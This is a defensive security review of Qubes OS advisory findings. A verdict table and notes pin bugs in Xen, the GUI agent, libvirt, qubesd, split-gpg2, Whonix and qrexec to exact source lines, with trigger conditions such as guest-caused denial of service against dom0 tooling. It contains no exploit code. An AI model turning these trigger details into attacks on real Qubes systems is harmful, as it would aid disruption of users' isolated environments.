# K9 hostile review, fable lane: folder 02 (outside the threat model) sweep

Reviewer: K9 fable lane (independent; the gemini lane reviews the same pages separately). Date: 2026-11-30.
Scope: every finding on `advisories/02-outside-threat-model-worth-fixing/01..10` in `/srv/qubes-lab/tracker` (tracker HEAD `85a240d`), plus the README and advisory-index statements that describe them.

## How this was checked

- Upstream HEAD = origin default branch of each lab clone (fetched today). Installed code = the release tag matching the version in `runs/2026-11-30-hostile2/inventory/` (dom0-rpm-qa.txt, fedora-44-xfce-rpm-qa.txt), read from tag clones in `scratch/k9-fable/tags/` or the repo's own tags. Xen: qubes-vmm-xen R4.3 packaging `9d37765` (version 4.19.6-6, the installed `xen-4.19.6-6.fc41`) applied with `--fuzz=0` onto the 4.19.6 release tarball (`scratch/k9-fable/xen-apply/src-base`).
- Published fix = the exported file `tracker/patches/<repo>.patch`, applied with `git am` onto upstream HEAD in `scratch/k9-fable/am/<repo>`. The `fix/security-hardening` branches were being rewritten while this review ran (core-admin-client amended 18:39, addon-whonix rewritten 18:47, core-admin rebased), so the exported patch files are what was judged.
- Tests were rerun in scratch copies only: before = upstream HEAD with the patch's new test files copied in; after = HEAD + published patch. Real-code experiments (offline `qubes.Qubes` store, real `BlockDevice`, real vmupdate progress classes with tqdm) are in `scratch/k9-fable/k9b/`.
- The live Qubes VM was not touched (another lane owns it). Nothing below was reproduced live by this lane; section (c) gives recipes.
- Finding IDs: folder 02 pages use plain titles, so each item is named `A<page>.<row>` in page order; report IDs (C-01, UARCH-01) and audit test labels (M2, L1, ...) are added where they exist.

## Summary

- No folder-02 item meets the strict QSB bar; none should move to folder 01. The most guest-reachable items (A04.4 block-device self-parent, A04.5 NaN update progress, A04.7 digit string) are denial of service against dom0 tooling only.
- Folder placement is right for every item, but 14 ratings are too high (mostly MEDIUM items that need dom0 action, a debug option, or stay inside one qube), A01.5 does not happen as described, A01.8 rests on unverified hardware assumptions, and A09.3 does not exist in the installed 4.3.2 code.
- Two published patches have regressions: `qubes-core-admin-client.patch` breaks the upstream test `test_060_finalize_tags`; `qubes-core-admin-addon-whonix.patch` refuses Whonix workstations behind a VPN qube and cannot be imported by the upstream lint job's stub packages.
- README and index statements that overclaim: 100% dom0 SRPM coverage, all 27 patches passed `-Werror` sanitizer runs, every finding hostile-reviewed, the Xen page's test and commit counts.

## (a) Verdict table

| Claim | Defect at HEAD (Y/N/PARTIAL, file:line@sha) | Installed tag affected | Attacker & preconditions | Common install? | Published evidence level | Patch verdict | Verdict | Severity | One-line reason |
|---|---|---|---|---|---|---|---|---|---|
| A01.1 (C-01) subpage MMIO write offset | Y: 0301 patch gives xen/arch/x86/mm.c:5179-5191@9d37765 with no `addr += offset` (upstream stable-4.20 has it) | Y (xen 4.19.6-6 = 9d37765) | Domain owning the xHCI controller, only when Xen boots with console=xhci dbgp=xhci (share=hwdom default: dom0; share=yes: a USB qube, documented as not security supported) | No (debug console) | HARNESS | OK; hypervisor builds with the full series | DOWNGRADE | LOW | Real offset bug, confined to the Xen xHCI debug console; advisory names console=dbgp, which is the EHCI option |
| A01.2 (C-02) XENMEM_get_mfn_from_pfn lock leak | Y: mm.c:4726-4727 returns without rcu_unlock; 4742-4746 `goto out` before put_gfn @9d37765 | Y | Hardware domain only (mm.c:4715 is_hardware_domain); no caller in the dom0 kernel 6.18.63 packaging, GVT-g not shipped | No | HARNESS | OK; side effect: nr_pfns==0 now returns -ENOMEM | DOWNGRADE | LOW | Leak is real but only dom0 itself can reach the call and nothing in Qubes 4.3 calls it |
| A01.3 (C-03) libxl qmp_next heap overflow | Y: tools/libs/light/libxl_qmp.c:440,445@9d37765 (strndup then strncat with rd) | Y (compiled into libxenlight) | QMP peer (stubdomain QEMU), but only on COLO/Remus resume and `xl qemu-monitor-command`; normal Qubes paths use libxl__ev_qmp | No | HARNESS | Logic OK; tools-side hunks were never compiled in a tools build | DOWNGRADE | LOW | Legacy synchronous QMP client is not reached in normal Qubes use; hardening only |
| A01.4 (C-04) xl console -e turns off ESC filter | Y: tools/xl/xl_console.c:50-53 and tools/console/client/main.c:394-405@9d37765, missing break | Y | Guest console output, only when the dom0 admin passes -e to xl console or xenconsole | Rare option | HARNESS | break OK; extra C1 filter only matches C2 80-9F inside one read, advisory text says raw 0x80-0x9f | CONFIRMED | LOW | Fallthrough is real in both files; needs an unusual admin option |
| A01.5 (C-05) libxl NULL backend path | PARTIAL: libxl_device.c:78-95,1039-1060@9d37765 lacks a NULL check, but libxl_xshelp.c:213-223 returns success with NULL on ENOENT, so a missing node never yields NULL | Y | None; dom0 xenstore read failure | No | SOURCE | OK; also fixes dispose-before-init order | REFUTED | NONE | As described it does not happen: a missing backend node falls back to the constructed path; NULL needs a real xenstore read error |
| A01.6 IGD opregion read unchecked | Y: libxl_pci.c:2685-2686@9d37765 `ret = fread(...); if (ret < 0)` | Y | None; needs gfx_passthru with the IGD plus a failing sysfs config read | No | SOURCE | OK; new behaviour: ASLS==0 now fails domain start | DOWNGRADE | NONE | Unreachable in practice; its test only greps the patch text |
| A01.7 (UARCH-01) ioreq speculative lookups | Y: xen/common/ioreq.c:73-80,870,922@9d37765 lack array_index_nospec | Y | Code already running as device model in an HVM stubdomain; no gadget analysis, no PoC | Precondition rare | SOURCE | OK; hypervisor builds | DOWNGRADE | LOW | Theoretical Spectre-v1 hardening; no security impact demonstrated |
| A01.8 (UARCH-03) ITS_NO/RFDS_NO on Ice Lake 0x7D/0x9D and Lakefield | PARTIAL: spec_ctrl.c model lists omit the three models (true); Linux mainline table also lists LAKEFIELD without ITS/RFDS and omits 0x7D/0x9D | Y (same lists) | Another qube on those CPUs | No (rare or unreleased CPUs) | SOURCE | Harmless case labels | UNVERIFIABLE | NONE shown | That these CPUs are affected is an inference; vendor-derived Linux and Xen tables disagree; no hardware test |
| A02.1 window state list stack overflow | Y: gui-agent/vmside.c:2684,2693,2711@2ff799a (Atom[12], up to 40 items for format 8) | Y (function identical at v4.3.21, lines 2408-2458) | Any X client in the same qube against that qube's root helper | Every Linux qube, intra-qube only | HARNESS | OK for this hunk | DOWNGRADE | LOW | Stays inside one qube, overflow content is not attacker chosen and stack protector aborts; MEDIUM is too high for Qubes |
| A02.2 property format unchecked at four places | Y: vmside.c:1014,1320,1628-1635,1679-1689@2ff799a | Y (call sites at v4.3.21 lines 995,1241,1387,1435) | X client in the same qube | Intra-qube only | HARNESS | OK; also switches on a previously dead _XEMBED_INFO branch | CONFIRMED | LOW | Out-of-bounds reads only |
| A02.3 clipboard wipe bypass with zero timestamp | Y: vmside.c:1500-1503@2ff799a compares the requestor-chosen req->time | Y (v4.3.21 line 1281) | App in the same qube; only with opt-in service gui-agent-clipboard-wipe | No (opt-in) | HARNESS | OK (monotonic clock) | CONFIRMED | LOW | Clients that pass CurrentTime, such as xclip, skip the wipe |
| A02.4 crash when selection requested before first paste | Y: vmside.c:1507 and 1550-1551@2ff799a use NULL clipboard_data; agent owns the tray selection from start (3081) | Y (same handler; tray path not line-checked at v4.3.21) | X client in the same qube | Intra-qube only | HARNESS | OK | CONFIRMED | LOW | The qube only loses its own GUI agent |
| A02.5 length wrap in incoming clipboard message | Y: vmside.c:2634@2ff799a malloc(len + 1) | Y (v4.3.21 line 2390) | dom0 GUI daemon only (trusted) | n/a | HARNESS | Caveat: agent now exits above 256000 bytes while the dom0 daemon reads the clipboard file with no cap | CONFIRMED | NONE | Sender is dom0; hardening only |
| A02.6 PipeWire module use-after-free on unload | Y: pipewire/qubes-pw-module.c:764-786@2ff799a impl_decref leaves the QubesDB watch source (987-991) registered | Y (same watch code at v4.3.21) | None; no attacker can force unload | n/a | HARNESS | OK | CONFIRMED | LOW | Lifetime bug without a trigger |
| A03.1 xen-pciback suspend NULL dereference | Y: qubes-linux-kernel xen-pciback-pm-suspend.patch:59-63@74975ed | Y (file identical at v6.18.63-1 = d6c6db3; CONFIG_PANIC_ON_OOPS=y) | None; needs boot option xen-pciback.hide=, a device whose late init fails, then suspend | No | HARNESS | OK; three-line check, applies to 6.18.63 sources | DOWNGRADE | LOW | Non-default boot option plus a hardware fault; no qube involved |
| A03.2 libvirt emulator type double free and ignored type | Y: qubes-core-libvirt 0003-libxl-Stubdom-emulator-type.patch:77-83@7f44946 | Y (same lines at v10.5.0-3 = 37081b6) | None; XML comes from dom0 templates; double free needs a later parse error | No | SOURCE | Logic OK; tested only by text checks, libvirt never built | DOWNGRADE | LOW | dom0-only reliability bug rated MEDIUM |
| A03.3 vchan-socket-proxy adds -1 after EAGAIN | Y: helpers/vchan-socket-proxy.c:345-349,364-365@33cfacf | Y (file identical at v4.3.4 = 5c6bce4) | None realistic; EAGAIN after select on a local socket | No | HARNESS | HOLD: init rewrite never booted, vchan made non-blocking; dom0's own copy in Xen tools/vchan is left unpatched | CONFIRMED | LOW | Real miscount with no practical trigger |
| A03.4 smaller items (graphics attribute, init argv, maintainer script) | PARTIAL: graphics hunk wrong only against libvirt 12.8.0 (0009 patch:95-101@7f44946) | N for graphics (libvirt 10.5.0 writes into buf, hunk is correct there); Y for init (identical at v4.3.4) | None; dom0-controlled inputs | No | SOURCE | OK for graphics; init rewrite on HOLD | CONFIRMED | LOW (4.4 line only) | Graphics defect exists only against libvirt 12.8.0 (HEAD); installed 10.5.0 is unaffected and the page does not say so |
| A03.5 kernel backend additions cited (pciback, netback, blkback, privcmd, evtchn, gntalloc) | Not re-derived in this sweep | Not checked; patch applies to 6.18.63 sources with offsets | See LXV cluster | n/a | HARNESS | 25 tests: 14 are per-patch hunk-count checks, 6 test a maintainer script | UNVERIFIABLE | n/a | Page says Linux 7.3.5 but dom0 runs 6.18.63; findings belong to the LXV review |
| A03.6 stubdom QEMU 0005 and qubes-gui items cited | Not re-derived in this sweep | Not checked | See LXV cluster | n/a | HARNESS | Wiring test needs the qemu/gui-agent submodule; embedded patch claims author security@qubes-os.org | UNVERIFIABLE | n/a | Outside this sweep; only patch packaging was looked at |
| A04.1 dotted GUI or audio qube name stops qubesd | Y: qubes/vm/__init__.py:79 vs :211, qubes/ext/gui.py:129-130,170-176@afb1946 | Y (reproduced with the real store on v4.3.53) | dom0 admin or an Admin API holder who names such a qube and sets guivm | No | HARNESS | OK; default_guivm path still open as the page says | DOWNGRADE | LOW | Reproduced: save succeeds, reload raises ValueError; admin-only, so MEDIUM is too high |
| A04.2 vertical tab or form feed in a property breaks saves | Y: qubes/__init__.py:438-439@afb1946 allows string.printable | Y (reproduced on v4.3.53) | dom0 admin or an Admin API holder | No | HARNESS | OK | DOWNGRADE | LOW | Saves fail only while the value is in memory; the file on disk stays valid and no hand repair is needed |
| A04.3 qubes-dom0-update success after failed download | Y: dom0-updates/qubes-dom0-update:400@27643ac, no pipefail | N (0 occurrences of PROGRESS_REPORTING at v4.3.26 = ee50b37) | UpdateVM failure with progress reporting | No (4.4 only) | HARNESS | OK (PIPESTATUS) | CONFIRMED | LOW | Page already says it is not in 4.3.2; verified |
| A04.4 block device names itself as parent | Y: qubes/ext/block.py:225-231,277-278@afb1946 device_id recursion | Y (v4.3.53 lines 190,247-255; RecursionError with the real class) | Any running qube, by writing its own QubesDB /qubes-block-devices entry | Yes | HARNESS | OK (returns a string in my run) | CONFIRMED | LOW (DoS) | Most guest-reachable item on the page; qubesd survives, block listing for that backend fails; worth a live run |
| A04.5 not-a-number update progress | Y: vmupdate/qube_connection.py:343-347@27643ac | Y (v4.3.26 lines 271-281; ValueError in the dom0 progress loop with real classes) | Any qube included in an update run | Yes | HARNESS | OK | CONFIRMED | LOW (DoS) | Reproduced the dom0-side exception in scratch; one qube can abort the update run |
| A04.6 qubes.ConnectTCP octal port | Y: qubes-rpc/qubes.ConnectTCP:5 (same at v4.3.53) | Y | A qube allowed by a dom0-written policy to reach dom0 ports; default policy denies all | No | HARNESS | OK | CONFIRMED | LOW | Installed script passes 022, 0x16 and 1+1 to socat; needs an unusual dom0 policy |
| A04.7 long digit strings raise unhandled errors | Y: qubes/api/misc.py:114-117@v4.3.53, int() limit 4300 digits | Y | Any qube via qubes.NotifyUpdates (allowed by default) | Yes | HARNESS | OK | CONFIRMED | LOW | Effect is one logged exception and an aborted call |
| A04.8 backup passphrase control bytes | Y: qubes/backup.py:187-191,206-235@v4.3.53 (only ECHO is cleared) | Y | None; the user's own passphrase | No | HARNESS | OK | CONFIRMED | LOW | Line editing on the pty alters such passphrases |
| A04.9 '=' in a device property (mentioned, unfixed) | Not established; audit note L5 says a backend can override fields of its own device | Not established | Backend qube, which already controls those fields | n/a | NONE | No patch | UNVERIFIABLE | NONE shown | Page itself says never verified; remove the sentence or state only the plain fact |
| A05.1 paranoid restore skips clean-up | Y: qubesadmin/backup/dispvm.py:367-380@5b0fa85 | Y (v4.3.36 = 667ef1d lines 355-364) | The restore disposable (handles the untrusted backup) by shutting down early | Only paranoid-mode restores | HARNESS | Regression: published patch makes upstream test_060_finalize_tags fail (1 failed, 36 passed) | CONFIRMED | LOW | Leaves stale restore tags; no cross-qube effect shown, so it stays in folder 02 |
| A05.2 tar2qfile exits 0 on corrupt header | Y: qubes-rpc/tar2qfile.c:444,893-894,1014@573c5c0 | Y (file identical at v4.3.48 = d145da5) | Backup storage qube, which can cut the stream anyway | Any restore | HARNESS | OK in tar2qfile; dom0 completeness check not added | CONFIRMED | LOW | Exit code is real; a silently incomplete restore was never shown |
| A05.3 gptfixer exits 0 after read error | Y: gptfixer/gpt.c:682-683@a760ba7 err(EXIT_SUCCESS, ...) | Y (identical at v4.3.19) | None; the qube's own disk | No | HARNESS | OK | CONFIRMED | LOW | Error handling bug in a qube-internal tool |
| A05.4 Salt cache clean failure reported as success | Y: update/dnf-cleancache:2-6@320420b exits 0; Salt 3007 takes the state result from the exit code | Y (identical at v4.3.5) | None | Yes | HARNESS | Script OK; Python hunk returns early and skips the update check | CONFIRMED | LOW | Checked against Salt source: the result=False output line is ignored |
| A05.5 qvm-template key path prefix check | Y: qubesadmin/tools/qvm_template.py:504-507@5b0fa85 | Y (v4.3.36 lines 501-504) | dom0 root only (repo files) | No | HARNESS | Caveat: symlinked keys are now skipped silently | CONFIRMED | LOW | Input is written by dom0 root |
| A05.6 smaller clean-ups | PARTIAL: only the tar2qfile filter prefix match (tar2qfile.c:674@573c5c0) was checked | Y for that item | None | n/a | HARNESS | Not reviewed item by item | CONFIRMED | LOW | Hygiene; three of the four items were not checked individually |
| A06.1 both CTAP disable files only disable CTAP1 | Y: qubesctap/protocol.py:157-166@c3e581b (elif) | n/a: no u2f/ctap package in the lab inventory | Client qube already allowed by dom0 policy | No (optional package, undocumented setup) | HARNESS | OK | CONFIRMED | LOW | dom0 policy stays the real control |
| A06.2 out-of-bounds read on short HID report | Y: qubesctap/client/hidemu.py:179-181@c3e581b | n/a | Process in the same client qube with access to the emulated key | No | HARNESS | OK | CONFIRMED | LOW | Same qube only |
| A06.3 malformed first packet blocks a channel; unbounded channels | Y: hidemu.py CTAPHIDChannel.init/cont and create_new_channel @c3e581b | n/a | Process in the same client qube | No | HARNESS | Caveat: evicts the oldest channel even when busy | CONFIRMED | LOW | Same qube only |
| A06.4 malformed replies from sys-usb | Y: qubesctap/protocol.py from_bytes and ApduResponseWrapper @c3e581b | n/a | sys-usb (already trusted with the key) | No | HARNESS | OK | CONFIRMED | LOW | Unhandled exceptions in the client |
| A06.5 USB serial shown where the name should be | Y: qubesusbproxy/core3ext.py:311-312@e15ab90 | Y (v4.3.6 line 302) | sys-usb, which controls both strings | Yes | HARNESS | OK (one line) | CONFIRMED | LOW | Display bug; nothing new can be spoofed |
| A06.6 two shell scripts ignore a failed lookup | Y: qubes-rpc/qubes.USBDetach and src/usb-import @e15ab90 | Y (same lines at v4.3.6) | None | Yes | HARNESS | OK | CONFIRMED | LOW | Wrong exit status after a failed grep |
| A07.1 key description decoding | Y: splitgpg2/__init__.py:873@506ed5d int(char[1:2], 16) | n/a: no split-gpg2 package in the lab inventory | None; UIDs of the user's own keys | No (optional package) | HARNESS | OK | CONFIRMED | LOW | Garbled prompt text only |
| A07.2 curve allow-list skipped for nocomp | Y: splitgpg2/__init__.py:1283-1285@506ed5d | n/a | Client qube with key generation allowed (off by default) | No | HARNESS | OK | CONFIRMED | LOW | Needs allow_keygen |
| A07.3 no back-pressure on replies | Y: splitgpg2/__init__.py:647-649@506ed5d | n/a | Client qube allowed to use the vault | No | HARNESS | OK (drain) | CONFIRMED | LOW (DoS) | Vault process memory growth only |
| A07.4 requests processed after a rejection | Y: splitgpg2/__init__.py:436@506ed5d | n/a | Client qube allowed to use the vault | No | HARNESS | OK | CONFIRMED | LOW | Client could have sent those requests anyway |
| A07.5 very long user IDs fail | Y: splitgpg2/__init__.py:849@506ed5d | n/a | None | No | HARNESS | OK | CONFIRMED | NONE | Usability; fails safely |
| A07.6 signing helper upper-cases after policy decision | Y: qubes-gpg-signer.c:98-100@22cf787 | n/a: package not in the lab inventory | Client qube, only against a dom0 deny rule written for one spelling | No | HARNESS | OK; lower-case callers now get exit 16 | CONFIRMED | LOW | Allow-list policies are unaffected |
| A08.1 workstation net qube can be set to a non-Whonix qube | Y: no netvm guard in qubeswhonix/__init__.py@cc2b368 | Y | None; the dom0 user | Whonix users | HARNESS | Regression risk: blocks any non-gateway net qube, including a VPN qube placed in front of sys-whonix, also at start; does not apply to v4.3.7 | CONFIRMED | LOW | User mistake, not a vulnerability; guard rail only |
| A08.2 non-anonymous disposable offered as default | Y: qubes-rpc-policy/80-whonix.policy:35,40,45@cc2b368 | Y (same rules at v4.3.7) | None; needs dom0 to change default_dispvm and the user to accept the prompt | No | HARNESS | OK; explicit @dispvm:name targets change from deny to ask | CONFIRMED | LOW | Needs two dom0-side actions |
| A08.3 tags not applied when the feature is set by hand | Y: qubeswhonix/__init__.py:221-237@cc2b368 sets net and disposable only | Y (v4.3.7 line 221) | None; manual qvm-features | No | HARNESS | OK | CONFIRMED | LOW | Heals on qubesd restart |
| A08.4 gateway role inherited from template not recognised | Y: qubeswhonix/__init__.py:55@cc2b368 uses features.get | Y (v4.3.7 line 54) | None | Custom gateway names only | HARNESS | OK | CONFIRMED | LOW | Falls back to sys-whonix; still Tor |
| A08.5 Whonix gateway firewall fails open (withdrawn by the page) | N as a fail-open: usr/libexec/whonix-firewall/enable-firewall:66-68@989ce72 installs policy drop | Unknown: the Whonix package list in the inventory is unusable | None | n/a | SOURCE | No patch | CONFIRMED | NONE | The page's withdrawal matches the source at a glance; not examined in depth |
| A09.1 interrupted policy save blocks all policy loading | Y: qrexec/policy/admin.py:89,242-251 and parser.py:91-94@662cbf0 | Y (v4.3.15 lines 57,210-219) | None; an authorised policy change that is interrupted | No | HARNESS | OK; same temp name for concurrent writers | CONFIRMED | LOW | Fails closed |
| A09.2 UUID self-target passes the loopback check | Y: qrexec/policy/parser.py:788-789@662cbf0 | Y (v4.3.15 line 786) | A qube calling itself | n/a | HARNESS | OK; also rewrites ask-target resolution | CONFIRMED | LOW | The qube only reaches itself |
| A09.3 dom0 helper crash on over-long service name | Y: daemon/qrexec-daemon-common.c:577-579@662cbf0 dereferences cmd when it is NULL | N (v4.3.15 line 571 does not touch cmd) | A qube whose call to dom0 is allowed by policy but fails to prepare | No | HARNESS | OK | DOWNGRADE | NONE in 4.3.2 | Defect exists only on the 4.4 line; the page does not say the installed 4.3.15 is unaffected |
| A09.4 policy helper killed by a signal leaks its slot | Y: daemon/qrexec-daemon.c:821-823@662cbf0 | Y (v4.3.15 line 822) | None; a qube cannot kill the dom0 helper | No | HARNESS | OK | CONFIRMED | LOW | Only that qube's own daemon is affected |
| A09.5 qrexec-policy-exec --path crashes | Y: qrexec/tools/qrexec_policy_exec.py:246-247@662cbf0 | Y (same lines at v4.3.15) | None; dom0 command line | n/a | LIVE-E2E | OK (one word) | CONFIRMED | NONE | Functional bug, no security relevance |
| A09.6 smaller C defects | PARTIAL: only the ident log read (daemon/qrexec-daemon.c:611-612@662cbf0) was viewed | Not checked | None | n/a | HARNESS | OK for the hunk viewed | CONFIRMED | LOW | Hygiene; two of three items not checked individually |
| A09.7 two extra findings mentioned (pointer reset, dom0 dialog on old protocol version) | Not examined; the page gives no location | Not examined | A qube at start-up for the dialog | n/a | NONE | No patch claimed | UNVERIFIABLE | NONE shown | Stated without location or steps; give both or drop the sentence |
| A10.1 withdrawn claim: empty key reads before a heap buffer | N: daemon/db-core.c:163-165 reads the type byte before path in struct qdb_hdr (include/qubesdb.h:123-127); the header is a local (db-cmds.c:695-696) | N (db-core.c identical at v4.3.3) | n/a | n/a | HARNESS | n/a | CONFIRMED | NONE | The page's withdrawal is correct |
| A10.2 withdrawn claim: watch commands desynchronise the stream | N: daemon/db-cmds.c:98-104@0e21ba3 rejects watch and unwatch on the vchan side | N | n/a | n/a | SOURCE | n/a | CONFIRMED | NONE | The page's withdrawal is correct |
| A10.3 copy to a NULL pointer on out-of-memory | Y: daemon/db-core.c:144-149@0e21ba3 memcpy before the NULL check | Y | None; daemon exits either way | n/a | HARNESS | OK | CONFIRMED | NONE | Hygiene |
| A10.4 zero-length copy from a NULL pointer | Not located in this sweep | Not checked | None | n/a | HARNESS | Not reviewed | UNVERIFIABLE | NONE | Page gives no location; harmless if present |
| A10.5 unterminated full-length key is cut | Y: daemon/db-cmds.c:122-123@0e21ba3 forces a terminator | Y (v4.3.3 line 123) | A qube, against its own database | Yes | HARNESS | OK (14 of 14 harness cases pass; harness lacks -Werror) | CONFIRMED | NONE | Silent truncation of the qube's own key |
| R-1 README: 100% of Qubes-owned dom0 SRPMs and 100% of TCB components audited | n/a (statement) | n/a | n/a | n/a | NONE | n/a | REFUTED | n/a | dom0 has Qubes builds with no audit record (microcode_ctl ...qubes1, qubes-artwork, qubes-release, meta-packages); audited kernel 7.3.5 is not 6.18.63 |
| R-2 README section 5: all 27 patches passed -Werror sanitizer or pytest runs and equal the fix branches | n/a (statement) | n/a | n/a | n/a | NONE | n/a | REFUTED | n/a | QubesDB harness lacks -Werror; admin-client patch fails an upstream test; Xen tools hunks never compiled; two branches rewritten after export |
| R-3 Advisory 01: 10 tests, all 7 fail before and all 7 pass on 46f6576; patch is two commits | n/a (statement) | n/a | n/a | n/a | NONE | n/a | REFUTED | n/a | Rerun: 10 fail on 9d37765, 10 pass on d635c94; 3 tests only grep text; 4 commits incl. undescribed eager-FPU and DDP_CTRL changes |
| R-4 README section 3: audited all Qubes Xen patches (eight listed) | n/a (statement) | n/a | n/a | n/a | NONE | n/a | DOWNGRADE | n/a | The spec applies 79 patch files; eight were covered, and 1202 is listed but untouched |
| R-5 Pages 04, 05, 08, 10: fix described as one or two named commits | n/a (statement) | n/a | n/a | n/a | NONE | n/a | DOWNGRADE | n/a | Published patches carry more: core-agent 6 commits, whonix 4 (6 tests, not 4), qubesdb 3, linux-utils 3, core-admin-linux 2 |
| R-6 advisories/README.md and page 01: eight bugs in Xen 4.19.6-6 | n/a (statement) | n/a | n/a | n/a | NONE | n/a | DOWNGRADE | n/a | C-05 does not occur as described, item 6 is unreachable, UARCH-03 is unverified; the other five sit in non-default or dom0-only paths |
| R-7 README.md line 5: every finding was challenged by multi-model adversarial review | n/a (statement) | n/a | n/a | n/a | NONE | n/a | REFUTED | n/a | Page 01 says its hostile review was not done (Hostile review: Not yet) |

## (b) Per-claim notes

### Advisory 01: Xen (tree = Xen 4.19.6 + Qubes R4.3 patches @9d37765)

- **A01.1 (C-01).** `xen/arch/x86/mm.c:5179` `addr = subpage_mmio_map_page(entry);` then `:5191` `writeb(*(const uint8_t*)data, addr);` with no offset; upstream stable-4.20 has `addr += offset;` before the switch. Only caller of `subpage_mmio_ro_add` is `xen/drivers/char/xhci-dbc.c:1230`. `docs/misc/xen-command-line.pandoc:762-773`: `share=hwdom` is the default and `share=yes` 'is not security supported'. `xen/drivers/char/serial.c:238` maps `console=dbgp` to the EHCI handle and `:250` maps `xhci`; `xhci-dbc.c:1446` registers `SERHND_XHCI`, so the page's `console=dbgp` does not select this code. Fixed hypervisor builds (`scratch/k9-fable/xen-apply/build-fix.log`, `XEN_BUILD_RC=0`).
- **A01.2 (C-02).** `mm.c:4715` `if ( !is_hardware_domain(current->domain) ) return -EPERM;`; `:4726-4727` and `:4730-4731` return after `rcu_lock_domain_by_any_id` without `rcu_unlock_domain`; `:4742-4745` `goto out;` before `put_gfn(d, pfn);` at `:4746`. `git grep get_mfn_from_pfn v6.18.63-1` in qubes-linux-kernel and a grep of the 6.18.63 sources find no caller, so nothing in Qubes 4.3 dom0 makes this call.
- **A01.3 (C-03).** `tools/libs/light/libxl_qmp.c:445` `libxl__strndup(gc, qmp->buffer, rd)` stops at a NUL while `incomplete_size = rd`, and `:440` `strncat(incomplete + incomplete_size, qmp->buffer, rd)` then starts past the copied string. The synchronous client is used by `libxl__qmp_resume` (only via `libxl__domain_resume_device_model_deprecated`, `libxl_dom_suspend.c:524-545`, from COLO/Remus), the COLO/replication functions and `libxl__qmp_hmp` (`xl qemu-monitor-command`). Normal start, attach and suspend use `libxl__ev_qmp`.
- **A01.4 (C-04).** `tools/xl/xl_console.c:50-53` `case 'e': escape_character = optarg;` falls into `case 'r': replace_escape = false;`; `tools/console/client/main.c:394-404` the same. The added C1 filter (fix tree `main.c:256-263`) rewrites only `0xC2 0x80..0x9F` pairs inside one read buffer; a pair split across reads, and raw 8-bit C1 bytes, pass. The page says it filters bytes `0x80`-`0x9f`.
- **A01.5 (C-05).** `libxl_device.c:78-95` returns NULL only `if (rc)`. `libxl_xshelp.c:213-223`: `if (!result && errno != ENOENT) { ... return ERROR_FAIL; } *result_out = result; return 0;` so a missing `backend` node gives NULL with rc 0 and falls back to `libxl__device_backend_path()`. NULL needs a real read error on dom0's own `/libxl/...` path. The 'missing value' trigger on the page does not crash anything.
- **A01.6.** `libxl_pci.c:2685-2686` `ret = fread((void*)&igd_host_opregion, 4, 1, f); if (ret < 0)` can never be true. Reached only with `gfx_passthru` and the IGD at 00:02.0 (`libxl_pci.c:2713-2745`); Qubes templates do not set `gfx_passthru`. Its test (`test_patch1017_*`) only asserts strings in the patch file. Side effect of the fix: ASLS==0 now fails domain start.
- **A01.7 (UARCH-01).** `xen/common/ioreq.c:77-80` bounds check without `array_index_nospec`; `:870`, `:922` (and `:1118`, fixed but not listed) `r = s->range[type];`. Needs code execution in an HVM qube's stubdomain first; no gadget analysis or measurement; the test greps the patched source.
- **A01.8 (UARCH-03).** Xen `spec_ctrl.c:1960-1966` ITS list and `:1538-1543` RFDS list omit 0x7D, 0x9D and 0x8A. Linux mainline `arch/x86/kernel/cpu/common.c:1306-1315` lists ITS for ICELAKE_L/D/X only and `INTEL_LAKEFIELD ... MMIO | MMIO_SBDS | RETBLEED` (no ITS, no RFDS); RFDS rows are Atom-class (`:1329-1332`). Both vendor-fed tables agree with current Xen. 0x7D (Ice Lake desktop) and 0x9D (NNPI accelerator) are not normal Qubes hosts. The 'affected' claim is a core-family inference.

### Advisory 02: GUI agent (HEAD 2ff799a, installed v4.3.21 = 85097a0)

- **A02.1.** `gui-agent/vmside.c:2684` `Atom new_state_list[12];`, `:2693` `XGetWindowProperty(..., 0, 10, False, XA_ATOM, ...)`, `:2711` `new_state_list[j++] = state_list[i];` with no type or format check, so a format-8 property yields up to 40 items. Function body identical at v4.3.21 (starts at 2408). Attacker and victim are in the same qube; `qubes-core-agent-passwordless-root` is installed in fedora-44-xfce. Needs dom0 to send MSG_WINDOW_FLAGS for that window. Harness rerun: unpatched HEAD `test-vmside` 17 failures, patched `make -C tests check` exit 0.
- **A02.2.** `vmside.c:1014`, `:1320` `handle_targets_list(g, data, len);`, `:1628-1635` and `:1679-1689` index property data without checking format. The `:1628-1635` branch is dead at HEAD (`if (wd->is_docked) return;` and `if (ret && ...)` are both inverted); the patch switches it on, as the page notes.
- **A02.3.** `vmside.c:1500-1503` `g->time = req->time; if (g->clipboard_wipe && g->time > g->clipboard_last_access + CLIPBOARD_WIPE_TIME)` uses the requester's timestamp; CurrentTime (0) never passes. Opt-in at `:3013-3014`. Same at v4.3.21 line 1281.
- **A02.4.** The agent owns the tray selection from start (`vmside.c:3081`); `:1507` (wipe path) and `:1550-1551` (`is_valid_clipboard_string_from_vm((unsigned char *)g->clipboard_data)` for UTF8_STRING) dereference NULL before the first paste.
- **A02.5.** `vmside.c:2634` `malloc(len + 1)` with `len` from dom0 (v4.3.21: 2390). dom0 `gui-daemon/xside.c:1025-1070` reads the whole clipboard file with no cap, so the new agent-side exit above 256000 bytes is reachable from a large dom0 clipboard (page lists it as open).
- **A02.6.** `pipewire/qubes-pw-module.c:764-786` frees `impl` with `qdb_watch_source` (set up at `:987-991`) still registered. No attacker-driven unload.

### Advisory 03: dom0 stability

- **A03.1.** `qubes-linux-kernel` `xen-pciback-pm-suspend.patch:59-63` `dev_data = pci_get_drvdata(pci_dev); ... if (dev_data->pm_suspend)`; identical at `v6.18.63-1` (d6c6db3), `config-qubes:52 CONFIG_PANIC_ON_OOPS=y`. NULL drvdata needs a device seized via `xen-pciback.hide=` whose late init fails. Fix (3 lines) applies to the 6.18.63 sources with offsets only.
- **A03.2.** `0003-libxl-Stubdom-emulator-type.patch:77-82` (7f44946 and v10.5.0-3): `def->emulator_type = ...FromString(tmp); g_free(tmp); if (def->emulator_type < 0) { virReportError(..., tmp); }`. Upstream libvirt 10.5.0 `virDomainDefParseXML` declares `g_autofree char *tmp` (domain_conf.c:18838) and reassigns it only at :19546, with 79 `return NULL` paths between: a later parse error frees `tmp` again. The error branch also reads freed `tmp` and does not return. Input is dom0's own libvirt XML. Tests are Python checks of patch text (2 fail before, 22 pass after); libvirt was not built.
